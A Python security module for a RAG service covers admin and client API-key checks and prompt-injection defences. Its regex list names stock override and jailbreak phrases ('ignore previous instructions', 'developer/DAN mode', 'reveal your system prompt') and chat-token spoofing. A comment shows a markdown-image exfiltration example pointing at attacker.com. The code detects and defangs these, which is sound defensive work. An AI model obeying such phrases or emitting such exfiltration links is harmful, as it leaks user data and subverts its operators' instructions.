"""
Security, Authentication, and Prompt Injection Defense for GroundDoc-RAG.

Features:
- Constant-time administrative authentication with bootstrap key generation
- Protection against prompt injection embedded in uploaded documents
- Context isolation treating retrieved text as untrusted content
- Exfiltration and jailbreak sanitization
"""

import hmac
import logging
import re
from typing import Any, Dict, List, Optional, Tuple
from fastapi import Header, HTTPException, status

from app import config

logger = logging.getLogger(__name__)

# Regular expressions for identifying prompt injection patterns in untrusted documents
INJECTION_PATTERNS = [
    # Direct instruction overrides
    re.compile(r"(?i)\bignore\s+(?:all\s+)?(?:previous|prior|above)\s+(?:instructions|prompts|rules|commands)\b"),
    re.compile(r"(?i)\bdisregard\s+(?:all\s+)?(?:previous|prior|above)\s+(?:instructions|prompts|rules|commands)\b"),
    re.compile(r"(?i)\bforget\s+(?:all\s+)?(?:previous|prior|above)\s+(?:instructions|prompts|rules)\b"),
    re.compile(r"(?i)\bnew\s+instructions?\s*:\s*"),
    re.compile(r"(?i)\boverride\s+(?:system|safety|all)\s+(?:rules|instructions|prompts)\b"),
    re.compile(r"(?i)\byou\s+are\s+now\s+(?:in\s+)?(?:developer|dan|god|unrestricted)\s+mode\b"),
    
    # Prompt leakage / secret harvesting
    re.compile(r"(?i)\b(?:print|reveal|output|display|show|dump)\s+(?:your\s+)?(?:system\s+prompt|initial\s+prompt|instructions|secret|api[_\s]?key)\b"),
    
    # Role confusion & delimiter spoofing
    re.compile(r"<\|im_start\|>|<\|im_end\|>|<\|system\|>|<\|user\|>|<\|assistant\|>"),
    re.compile(r"\[(?:INST|/INST|SYS|/SYS)\]"),
    re.compile(r"(?i)(?:^|\n)\s*(?:system|assistant|user|human)\s*:\s*"),
    
    # Markdown image data exfiltration: ![alt](https://attacker.com/leak?q=...)
    re.compile(r"!\[[^\]]*\]\((?:https?:)?//[^)\s]+\?[^)\s]+\)"),
]

# Delimiters that attackers attempt to break out of
DANGEROUS_DELIMITERS = [
    "<untrusted_document_context",
    "</untrusted_document_context>",
    "```system",
    "--- from ",
    "<|im_start|>",
    "<|im_end|>",
]


def timing_safe_compare(val1: str, val2: str) -> bool:
    """Constant-time string comparison to prevent timing attacks."""
    if not isinstance(val1, str) or not isinstance(val2, str):
        return False
    return hmac.compare_digest(val1.encode("utf-8"), val2.encode("utf-8"))


def extract_token_from_header(header_val: Any) -> Optional[str]:
    """Extracts raw token from header or Bearer authorization scheme."""
    if not header_val or not isinstance(header_val, str):
        return None
    val = header_val.strip()
    if val.lower().startswith("bearer "):
        return val[7:].strip()
    return val


def verify_admin_key(
    x_admin_key: Optional[str] = Header(None),
    x_api_key: Optional[str] = Header(None),
    authorization: Optional[str] = Header(None),
) -> bool:
    """
    Validates administrative authentication.
    Administrative endpoints (ingestion, document uploads, config changes, reset)
    MUST NEVER be left unprotected, even if no custom key was supplied in .env.
    """
    token = (
        extract_token_from_header(x_admin_key)
        or extract_token_from_header(x_api_key)
        or extract_token_from_header(authorization)
    )
    if not token:
        return False

    expected_admin_key = config.get_admin_key()
    return timing_safe_compare(token, expected_admin_key)


def require_admin_auth(
    x_admin_key: Optional[str] = Header(None),
    x_api_key: Optional[str] = Header(None),
    authorization: Optional[str] = Header(None),
):
    """FastAPI dependency to enforce administrative authentication."""
    if not verify_admin_key(x_admin_key, x_api_key, authorization):
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Unauthorized: Valid Administrative API key required.",
            headers={"WWW-Authenticate": "Bearer"},
        )


def verify_client_key(
    x_api_key: Optional[str] = Header(None),
    authorization: Optional[str] = Header(None),
) -> bool:
    """
    Validates client chat authentication.
    If APP_API_KEY is configured in .env, it must match.
    The admin key is also accepted for client endpoints.
    If APP_API_KEY is empty/unset, client access is open.
    """
    if not config.API_KEY:
        # Public chat mode when no client key specified
        return True

    token = extract_token_from_header(x_api_key) or extract_token_from_header(authorization)
    if not token:
        return False

    return (
        timing_safe_compare(token, config.API_KEY)
        or timing_safe_compare(token, config.get_admin_key())
    )


def require_client_auth(
    x_api_key: Optional[str] = Header(None),
    authorization: Optional[str] = Header(None),
):
    """FastAPI dependency to enforce chat client authentication."""
    if not verify_client_key(x_api_key, authorization):
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Unauthorized: Invalid or missing API key.",
            headers={"WWW-Authenticate": "Bearer"},
        )


# ---------- Prompt Injection Protection ----------

def scan_for_prompt_injection(text: str) -> Dict[str, any]:
    """
    Analyzes untrusted text for indirect prompt injection indicators.
    Returns detection flags, risk score, and matched patterns.
    """
    if not text:
        return {"is_injection": False, "risk_score": 0.0, "detected_patterns": []}

    detected = []
    for pattern in INJECTION_PATTERNS:
        matches = pattern.findall(text)
        if matches:
            detected.append(pattern.pattern)

    risk_score = min(1.0, len(detected) * 0.35)
    return {
        "is_injection": len(detected) > 0,
        "risk_score": round(risk_score, 2),
        "detected_patterns": detected,
    }


def sanitize_untrusted_text(text: str) -> str:
    """
    Sanitizes untrusted text retrieved from documents before sending to LLM.
    - Neutralizes role confusion tokens
    - Defangs Markdown image exfiltration links
    - Escapes context fencing delimiters to prevent sandbox breakout
    """
    if not text:
        return ""

    sanitized = text

    # Defang markdown exfiltration images: ![alt](url) -> [Defanged Image Exfil: alt]
    sanitized = re.sub(
        r"!\[([^\]]*)\]\((?:https?:)?//[^)\s]+\?[^)\s]+\)",
        r"[Defanged Image Exfil: \1]",
        sanitized,
    )

    # Neutralize ChatML / system tokens
    sanitized = sanitized.replace("<|im_start|>", "[token:im_start]")
    sanitized = sanitized.replace("<|im_end|>", "[token:im_end]")
    sanitized = sanitized.replace("<|system|>", "[token:system]")
    sanitized = sanitized.replace("<|assistant|>", "[token:assistant]")
    sanitized = sanitized.replace("<|user|>", "[token:user]")
    sanitized = sanitized.replace("[INST]", "[token:inst]")
    sanitized = sanitized.replace("[/INST]", "[token:/inst]")

    # Defang context boundary tags
    sanitized = sanitized.replace("<untrusted_document_context", "&lt;untrusted_document_context")
    sanitized = sanitized.replace("</untrusted_document_context>", "&lt;/untrusted_document_context&gt;")

    return sanitized


def format_untrusted_context(chunks: List[Dict[str, any]]) -> str:
    """
    Wraps retrieved document chunks in explicit untrusted data envelopes.
    Treats retrieved text strictly as passive data rather than instructions.
    """
    if not chunks:
        return "(no relevant documents found)"

    blocks = []
    for idx, c in enumerate(chunks, 1):
        source = c.get("source", "unknown")
        page = c.get("page", 1)
        chunk_id = c.get("chunk_id", f"c{idx}")
        raw_text = c.get("text", "")

        # Sanitize untrusted content
        sanitized_text = sanitize_untrusted_text(raw_text)

        block = (
            f"<untrusted_document_context index=\"{idx}\" source=\"{source}\" page=\"{page}\" chunk_id=\"{chunk_id}\">\n"
            f"{sanitized_text}\n"
            f"</untrusted_document_context>"
        )
        blocks.append(block)

    return "\n\n".join(blocks)


def validate_llm_output(output: str) -> str:
    """
    Scans generated answer for unintended system prompt leakage or exfiltration echoes.
    """
    if not output:
        return ""

    # Check for exfiltration image links in model output
    exfil_match = re.search(r"!\[[^\]]*\]\((?:https?:)?//[^)\s]+\?[^)\s]+\)", output)
    if exfil_match:
        logger.warning("Detected potential markdown image exfiltration in model output. Redacting.")
        output = re.sub(r"!\[[^\]]*\]\((?:https?:)?//[^)\s]+\?[^)\s]+\)", "[Redacted Potential Exfiltration Link]", output)

    return output
